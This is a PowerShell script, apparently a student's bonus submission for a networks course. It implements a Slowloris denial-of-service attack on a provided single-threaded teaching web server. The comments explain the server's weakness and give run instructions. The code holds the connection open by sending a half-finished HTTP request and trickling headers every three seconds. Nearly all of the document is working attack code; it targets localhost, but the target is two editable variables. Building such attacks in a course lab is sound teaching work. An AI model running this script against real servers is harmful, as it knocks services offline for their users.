# slowloris.ps1  -  BONUS for Computer Networks Assignment 1
# Target: the provided single-threaded web server (web_server.cpp, Tutorial 5).
#
# Why it works:
#   web_server.cpp serves ONE client at a time (it says so itself in Section 7.10).
#   To read a request it loops in read_head() until it sees the blank line that
#   ends an HTTP head, waiting up to 5 seconds for each new piece of data.
#   This script opens ONE connection, starts a request, and then NEVER sends the
#   blank line. It dribbles a header line every 3 seconds so the 5-second timeout
#   never fires. The server stays stuck on this one client and cannot accept
#   anybody else. The browser cannot load the page until this script is stopped.
#
# How to run:
#   1. Start the server in another terminal:   web_server 8080 www
#   2. Run this script:                         powershell -ExecutionPolicy Bypass -File slowloris.ps1
#   3. Try http://localhost:8080/ in a browser - it will NOT load.
#   4. Press Ctrl+C here - the browser loads again at once.

$target = '127.0.0.1'
$port   = 8080

$client = New-Object System.Net.Sockets.TcpClient($target, $port)
$stream = $client.GetStream()
$enc    = [System.Text.Encoding]::ASCII

# Begin an HTTP request, but DO NOT send the final blank line (\r\n\r\n).
$begin = $enc.GetBytes("GET / HTTP/1.0`r`n")
$stream.Write($begin, 0, $begin.Length)
$stream.Flush()

Write-Host "[*] Connected to $target`:$port and sent a half request."
Write-Host "[*] The web server is now stuck on this ONE client."
Write-Host "[*] Open http://localhost:8080/ in your browser - it will hang."
Write-Host "[*] Press Ctrl+C to stop the attack and free the server."

# Keep the request unfinished forever: send one harmless header line every 3 s.
# 3 s is under the server's 5 s timeout, so it keeps waiting for the end that never comes.
while ($true) {
    $line = $enc.GetBytes("X-Keep-Alive: still-sending`r`n")
    $stream.Write($line, 0, $line.Length)
    $stream.Flush()
    Write-Host ("    held for {0} s ..." -f (Get-Date).ToString("HH:mm:ss"))
    Start-Sleep -Seconds 3
}
